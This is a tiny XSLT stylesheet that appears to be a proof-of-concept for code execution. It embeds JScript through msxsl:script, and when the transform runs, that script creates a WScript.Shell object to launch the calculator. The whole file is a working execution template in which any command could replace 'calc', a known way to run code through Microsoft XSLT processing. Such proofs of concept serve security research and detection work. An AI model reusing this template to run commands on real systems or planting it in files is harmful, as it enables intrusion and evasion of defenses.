<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" xmlns:u="urn:u">
<msxsl:script language="JScript" implements-prefix="u">
function e(){new ActiveXObject("WScript.Shell").Run("calc");return "";}
</msxsl:script>
<xsl:template match="/"><xsl:value-of select="u:e()"/></xsl:template>
</xsl:stylesheet>
